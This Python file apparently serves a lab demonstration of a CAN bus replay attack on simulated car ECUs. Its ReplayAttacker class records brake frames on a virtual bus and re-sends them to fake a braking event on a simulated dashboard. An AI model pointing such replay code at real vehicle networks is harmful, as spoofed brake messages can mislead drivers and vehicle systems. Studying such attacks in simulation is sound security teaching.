import time
import can


class ReplayAttacker:
    """Records real CAN traffic, then re-sends it later, exactly as captured."""

    def __init__(self, channel="vcan0"):
        self.bus = can.Bus(interface="virtual", channel=channel)
        self.recorded = []

    def record(self, target_id, duration=2):
        """Listens and stores every frame with a specific arbitration ID."""
        print(f"[replay] recording frames with ID=0x{target_id:03X} for {duration}s...")
        end = time.time() + duration
        while time.time() < end:
            msg = self.bus.recv(timeout=0.2)
            if msg and msg.arbitration_id == target_id:
                self.recorded.append(bytes(msg.data))
                print(f"[replay] captured: {msg.data.hex()}")

    def replay(self, target_id, delay_between=0.5):
        """Re-sends every captured frame, unchanged, later in time."""
        print(f"[replay] replaying {len(self.recorded)} captured frame(s)...")
        for data in self.recorded:
            msg = can.Message(arbitration_id=target_id, data=data, is_extended_id=False)
            self.bus.send(msg)
            print(f"[replay] re-sent: {data.hex()}")
            time.sleep(delay_between)

    def shutdown(self):
        self.bus.shutdown()


def run_replay_demo():
    import struct
    from ecus.brake import BrakeECU, BRAKE_ID
    from ecus.dashboard import DashboardECU

    brake = BrakeECU()
    dashboard = DashboardECU()
    brake.start()
    dashboard.start()

    attacker = ReplayAttacker()

    # Force a real, strong brake event so there's something interesting to capture
    brake.braking_ticks = 10
    attacker.record(BRAKE_ID, duration=2)

    print(f"\nDashboard while braking was real: {dashboard.status_line()}")

    # Let the real braking event end naturally
    time.sleep(2)
    print(f"Dashboard after braking ended:    {dashboard.status_line()}")

    # Now replay the captured frames, even though the driver isn't braking anymore
    print()
    attacker.replay(BRAKE_ID)
    time.sleep(0.3)
    print(f"Dashboard after REPLAY attack:    {dashboard.status_line()}")

    attacker.shutdown()
    brake.stop()
    dashboard.stop()